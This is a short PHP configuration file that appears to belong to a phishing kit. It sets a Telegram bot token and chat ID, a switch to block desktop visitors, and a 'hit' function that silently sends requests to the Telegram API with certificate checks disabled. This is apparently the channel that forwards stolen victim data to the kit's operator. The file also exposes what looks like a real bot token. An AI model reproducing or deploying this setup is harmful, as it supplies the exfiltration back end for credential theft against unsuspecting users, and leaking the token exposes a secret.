<?php

/*************************
 * AUTHOR :  SEIKO
 * CONTACT : t.me/els3iko 
**************************/

// Have a telegram bot? put the tokens here :D
$bot = '8076225333:AAGkmuCmpl3X5WOiZnwGkUlBW5UT2PHClqQ';
$chat_ids = array('-4829091078');

// Block PC & laptop devices? yes or no
$block_pc = "no";

// ✅ This function sends a GET request to the Telegram API silently
function hit($url) {
    $ch = curl_init();
    curl_setopt($ch, CURLOPT_URL, $url);
    curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
    curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
    curl_exec($ch);
    curl_close($ch);
}
?>
